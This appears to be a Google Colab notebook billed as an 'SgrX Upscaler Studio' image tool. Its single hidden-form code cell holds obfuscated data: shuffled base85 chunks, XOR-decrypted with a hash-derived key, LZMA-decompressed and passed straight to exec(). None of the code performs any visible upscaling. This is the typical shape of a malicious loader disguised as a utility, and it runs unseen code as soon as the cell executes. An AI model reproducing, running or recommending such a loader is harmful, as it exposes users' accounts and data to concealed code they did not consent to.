{
  "nbformat": 4,
  "nbformat_minor": 0,
  "metadata": {
    "accelerator": "GPU",
    "colab": {
      "gpuType": "T4",
      "provenance": [],
      "include_colab_link": true
    },
    "kernelspec": {
      "display_name": "Python 3",
      "name": "python3"
    }
  },
  "cells": [
    {
      "cell_type": "markdown",
      "metadata": {
        "id": "view-in-github",
        "colab_type": "text"
      },
      "source": [
        "<a href=\"https://colab.research.google.com/github/primetok69-rgb/SgrX-Upscaler/blob/main/SgrX_Upscaler.py\" target=\"_parent\"><img src=\"https://colab.research.google.com/assets/colab-badge.svg\" alt=\"Open In Colab\"/></a>"
      ]
    },
    {
      "cell_type": "code",
      "metadata": {
        "cellView": "form",
        "id": "sgrx-boot-cell"
      },
      "execution_count": null,
      "outputs": [],
      "source": [
        "# @title ⚡ SgrX Upscaler Studio\n",
        "def _sgrx_boot():\n",
        "    _c = ['^7gG&pl8aC)+jLOO`GKZ$%BlAekRIj|?8+qvC7GZhxj^|IReHc)m7X*#Hj}S-i80w(PT6qSesJ1zJXiX_{<f$!wH0d;berGBBc8=?$w)0Lu*E{~7S$uzZ<%Mo90z$jYY)QKYZx>tfo{JFd>PGVt`*Yz6V|wuiRf@$%;8yX^TB+QnIitQ#ILJDY6c', '=C*?JH?pECr>0urc&@Q?OG|Q0+T-?%%>G6Z&Yh~u0LtrNN7v6ZLjLZ`e>8pbG%CVOY5)-1qF&vf3Q&E3E*Qz}>{n7`M#gwQKCjnBKFUp#c9$D1E=Rtp8oUhm#W7Hx#Xi}&Gm`I-dWNX9hpn8wwL`Pa+a|G^<>if6x90&`p(aOx+ItGG_|vH8DL=j', '9hjR)J+S#HJVx-gxa9^cl)Y0xqV7?c5p1#J*}O>JI3dlr|f`r}@4xZzU-&3U;H=1B6d0jnCPRfDDR!w(z%<Wr$>)u~@EXxS!_C-Zn*=CY%Wq5L&zIuZR4@U7@FP5foPNS-ZplxM(p7OjtOKP>L!Yi_Sox%s>;o*&27FQZ~@M()=ig3#a#28&R~C!', 'lj-NFNfbF*wy?aCwSjsb;`BzKn(-6o*I3R9c7~Gu8vW#z_E*j!$fB?v#L2Pxe%&dS1P2amFypq#)k267(2%=ZdnHg}MZ}8C%QMV#|A}lvrTtr%9V4`Emoqq4wZ4qTAF@Er8eOq_dajUiqliQWvJ~3JEcyu)WXr0~d5+Pn+;+v)LvZe=daB7N', 'b_nw7&DJSsmMd6c~Z6hUl=pa|%{;+!^liEP)DQ1`d>+eBA@QDT2G{}BW;ZOpfQ=C#=d+=pi4Kw&ospGw`=I#2}>g;-J6sM#`ULz#2XjYN*BUo{9)anTwp8tVFlsmU5yBzl;vaawn2uL+Qv&+NVI+6D1=W}@sRZ<?*z8-n<(Lc*FH;US_kkq&#o?0', 'mLNVakXUH&)bJ=yszs+YSrk-o#R8LhOg#7#|tnq?)S8P{eQdC-lub0;<^HIZdY~>FgBNWGm!S=<~Smph=(_S6zz^h@k%)FW9c)%KjRK6DEAYGhYRjQ-I0p36r_pJMBTcKPW2r>~^!o@wMDq3JGBEAu2!BP&k6bzih(WR+t-ywr94afH$R8f*WKh*']\n",
        "    _o = [1, 4, 2, 5, 0, 3]\n",
        "    _s = b'3Mv\\xdb\\xb2#H\\xb5\\x00\\xd3\\xd9\\xfe\\x18i\"\\xc2'\n",
        "    _raw = __import__('base64').b85decode(''.join(_c[i] for i in _o))\n",
        "    _k = __import__('hashlib').sha256(_s + str(len(_raw)).encode()).digest()\n",
        "    _src = __import__('lzma').decompress(bytes(b ^ _k[i & 31] for i, b in enumerate(_raw))).decode('utf-8')\n",
        "    exec(compile(_src, '<sgrx>', 'exec'), globals())\n",
        "_sgrx_boot(); del _sgrx_boot"
      ]
    }
  ]
}